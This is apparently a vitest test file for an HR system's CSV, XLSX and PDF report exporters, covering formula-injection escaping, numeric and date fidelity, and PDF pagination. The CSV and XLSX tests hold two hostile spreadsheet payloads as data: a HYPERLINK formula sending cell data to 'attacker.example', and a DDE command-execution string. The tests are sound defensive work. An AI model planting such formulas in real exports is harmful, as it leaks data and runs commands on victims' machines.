import { inflateSync } from "node:zlib";

import { describe, expect, it } from "vitest";
import ExcelJS from "exceljs";

import { neutraliseCell, toCsv } from "@/lib/reports/csv";
import { renderXlsx } from "@/lib/reports/xlsx";
import { renderPdf } from "@/lib/reports/pdf";
import type { ReportRenderInput } from "@/lib/reports/types";

const GENERATED_AT = new Date("2026-07-29T08:15:00.000Z");

function input(
  columns: string[],
  rows: Record<string, unknown>[],
  overrides: Partial<ReportRenderInput> = {},
): ReportRenderInput {
  return {
    report: {
      code: "headcount_by_department",
      name: "Headcount by department",
      description: "Active employees grouped by department.",
      dataCategory: "headcount",
    },
    columns,
    rows,
    parameters: { p_as_of: "2026-07-29" },
    generatedAt: GENERATED_AT,
    generatedFor: "R. Moyo (HR Manager)",
    companyName: "Acacia Retail",
    ...overrides,
  };
}

// ---------------------------------------------------------------------------
// CSV: spreadsheet formula injection
// ---------------------------------------------------------------------------
describe("CSV formula injection", () => {
  it("neutralises every character a spreadsheet treats as a formula", () => {
    // The leading character is what decides it, so each is checked on its own.
    expect(neutraliseCell("=1+1")).toBe("'=1+1");
    expect(neutraliseCell("+1+1")).toBe("'+1+1");
    expect(neutraliseCell("-1+1")).toBe("'-1+1");
    expect(neutraliseCell("@SUM(A1)")).toBe("'@SUM(A1)");
    expect(neutraliseCell("\tSUM(A1)")).toBe("'\tSUM(A1)");
    expect(neutraliseCell("\r=1+1")).toBe("'\r=1+1");
  });

  it("neutralises the two payloads that actually matter", () => {
    const exfiltration = '=HYPERLINK("https://attacker.example/?x="&A1,"Click")';
    const dde = "=cmd|'/c calc'!A1";
    expect(neutraliseCell(exfiltration)).toBe(`'${exfiltration}`);
    expect(neutraliseCell(dde)).toBe(`'${dde}`);
  });

  it("leaves negative numbers alone so deductions still sum", () => {
    // The regression this guards: escaping every leading `-` turns every
    // payroll deduction into text and the finance manager's SUM comes out wrong.
    expect(neutraliseCell("-450.00")).toBe("-450.00");
    expect(neutraliseCell(-450.0)).toBe("-450");
    expect(neutraliseCell("+1200")).toBe("+1200");
    expect(neutraliseCell("-0.5")).toBe("-0.5");
    expect(neutraliseCell(".75")).toBe(".75");
  });

  it("escapes a value that is nearly a number but is not one", () => {
    expect(neutraliseCell("-1,200.00")).toBe("'-1,200.00");
    expect(neutraliseCell("-")).toBe("'-");
    expect(neutraliseCell("--5")).toBe("'--5");
  });

  it("carries the neutralisation through a whole file, headers included", () => {
    const csv = toCsv(
      ["employee", "deduction"],
      [
        { employee: "=HYPERLINK(0)", deduction: "-450.00" },
        { employee: "Chipo Ncube", deduction: "-1200.50" },
      ],
      { bom: false },
    );
    const lines = csv.split("\r\n");
    expect(lines[0]).toBe("employee,deduction");
    expect(lines[1]).toBe("'=HYPERLINK(0),-450.00");
    expect(lines[2]).toBe("Chipo Ncube,-1200.50");
  });

  it("quotes to RFC 4180 and writes a BOM by default", () => {
    const csv = toCsv(
      ["name"],
      [{ name: 'Ncube, "Chipo"' }, { name: "line\nbreak" }],
    );
    expect(csv.charCodeAt(0)).toBe(0xfeff);
    expect(csv).toContain('"Ncube, ""Chipo"""');
    expect(csv).toContain('"line\nbreak"');
  });
});

// ---------------------------------------------------------------------------
// XLSX: type fidelity
// ---------------------------------------------------------------------------
describe("XLSX type fidelity", () => {
  async function open(buffer: Buffer) {
    const wb = new ExcelJS.Workbook();
    await wb.xlsx.load(buffer as unknown as ArrayBuffer);
    return wb;
  }

  it("writes numbers as numbers and dates as dates, not as text", async () => {
    const buffer = await renderXlsx(
      input(
        ["department", "headcount", "gross_pay", "as_at"],
        [
          {
            department: "Finance",
            headcount: 12,
            gross_pay: 48250.75,
            as_at: "2026-07-29",
          },
        ],
      ),
    );
    const sheet = (await open(buffer)).getWorksheet("Headcount by department")!;
    const row = sheet.getRow(2);

    expect(typeof row.getCell(2).value).toBe("number");
    expect(row.getCell(2).value).toBe(12);
    expect(typeof row.getCell(3).value).toBe("number");
    expect(row.getCell(3).value).toBe(48250.75);
    expect(row.getCell(4).value).toBeInstanceOf(Date);
    expect((row.getCell(4).value as Date).toISOString()).toBe(
      "2026-07-29T00:00:00.000Z",
    );
  });

  it("keeps identifiers as text so leading zeros survive", async () => {
    // The failure this prevents: 0012345 exported as the number 12345, and the
    // employee then cannot be matched in the system the file was exported for.
    const buffer = await renderXlsx(
      input(
        ["employee_number", "national_id", "bank_account"],
        [
          {
            employee_number: "0012345",
            national_id: "63-1234567-A-12",
            bank_account: "00445566778",
          },
        ],
      ),
    );
    const sheet = (await open(buffer)).worksheets[0];
    const row = sheet.getRow(2);
    expect(row.getCell(1).value).toBe("0012345");
    expect(row.getCell(2).value).toBe("63-1234567-A-12");
    expect(row.getCell(3).value).toBe("00445566778");
  });

  it("stores a formula-looking string as text, not as a formula", async () => {
    const buffer = await renderXlsx(
      input(["note"], [{ note: "=cmd|'/c calc'!A1" }]),
    );
    const cell = (await open(buffer)).worksheets[0].getCell("A2");
    expect(cell.type).toBe(ExcelJS.ValueType.String);
    expect(cell.formula).toBeUndefined();
    expect(cell.value).toBe("=cmd|'/c calc'!A1");
  });

  it("carries the report's definition and scope inside the file", async () => {
    const buffer = await renderXlsx(input(["department"], [{ department: "Finance" }]));
    const about = (await open(buffer)).getWorksheet("About this report")!;
    // Column *keys* are a write-time convenience and are not stored in the
    // file, so a reloaded workbook is addressed by position.
    const values = about
      .getColumn(2)
      .values.map((v) => String(v ?? ""))
      .join("\n");
    expect(values).toContain("Headcount by department");
    expect(values).toContain("R. Moyo (HR Manager)");
    expect(values).toContain("p_as_of=2026-07-29");
    expect(values).toMatch(/entitled to read/i);
  });
});

// ---------------------------------------------------------------------------
// PDF: pagination and branding
// ---------------------------------------------------------------------------
describe("PDF rendering", () => {
  /** Page count without a parser: /Type /Page objects, excluding /Pages. */
  function pageCount(buffer: Buffer): number {
    return (buffer.toString("latin1").match(/\/Type\s*\/Page[^s]/g) ?? []).length;
  }

  /**
   * Text drawn into a PDF lives in Flate-compressed content streams, so
   * searching the raw bytes finds nothing and would pass just as happily
   * against a blank document. Every stream is inflated and the text-showing
   * operators are read out, which is the only way these assertions mean
   * anything.
   *
   * pdfkit writes kerned runs as a `TJ` array of hex strings with numeric
   * offsets between them — `[<48656164> 20 <636f756e74> 0] TJ` — so the hex
   * has to be decoded and the offsets dropped to get "Headcount" back.
   */
  function extractText(buffer: Buffer): string {
    const out: string[] = [];
    const raw = buffer.toString("latin1");
    // `[^d]` so the scan does not also match the "stream" inside "endstream".
    const re = /[^d]stream\r?\n/g;
    let match: RegExpExecArray | null;
    while ((match = re.exec(raw)) !== null) {
      const start = match.index + match[0].length;
      const end = raw.indexOf("endstream", start);
      if (end < 0) continue;
      let body: string;
      try {
        body = inflateSync(Buffer.from(raw.slice(start, end), "latin1")).toString(
          "latin1",
        );
      } catch {
        continue; // font programs and other non-Flate streams
      }

      for (const [, array] of body.matchAll(/\[([^\]]*)\]\s*TJ/g)) {
        let run = "";
        for (const [, hex, literal] of array.matchAll(
          /<([0-9A-Fa-f]*)>|\(((?:\\.|[^\\)])*)\)/g,
        )) {
          run +=
            hex !== undefined
              ? Buffer.from(hex, "hex").toString("latin1")
              : literal.replace(/\\([()\\])/g, "$1");
        }
        out.push(run);
      }
      for (const [, hex, literal] of body.matchAll(
        /<([0-9A-Fa-f]*)>\s*Tj|\(((?:\\.|[^\\)])*)\)\s*Tj/g,
      )) {
        out.push(
          hex !== undefined
            ? Buffer.from(hex, "hex").toString("latin1")
            : literal.replace(/\\([()\\])/g, "$1"),
        );
      }
    }
    return out.join("\n");
  }

  it("produces a valid PDF with a title drawn from the report", async () => {
    const buffer = await renderPdf(input(["department"], [{ department: "Finance" }]));
    expect(buffer.subarray(0, 5).toString()).toBe("%PDF-");
    expect(extractText(buffer)).toContain("Headcount by department");
  });

  it("paginates a long report and repeats the heading on every page", async () => {
    const rows = Array.from({ length: 400 }, (_, i) => ({
      department: `Department ${i}`,
      headcount: i,
    }));
    const buffer = await renderPdf(input(["department", "headcount"], rows));
    const pages = pageCount(buffer);
    expect(pages).toBeGreaterThan(1);

    const body = extractText(buffer);
    // The heading band is repeated, so the report name appears once per page.
    const titles = body.split("Headcount by department").length - 1;
    expect(titles).toBeGreaterThanOrEqual(pages);
    // And every page is numbered against the total.
    for (let p = 1; p <= pages; p += 1) {
      expect(body).toContain(`Page ${p} of ${pages}`);
    }
  });

  it("states who the export was scoped to on every page", async () => {
    const rows = Array.from({ length: 400 }, (_, i) => ({ department: `D${i}` }));
    const buffer = await renderPdf(input(["department"], rows));
    const body = extractText(buffer);
    const pages = pageCount(buffer);
    expect(body.split("R. Moyo (HR Manager)").length - 1).toBe(pages);
    expect(body.split("Confidential").length - 1).toBe(pages);
  });

  it("says so plainly when a report returns nothing", async () => {
    const buffer = await renderPdf(input(["department"], []));
    expect(extractText(buffer)).toMatch(/returned no rows/);
  });
});
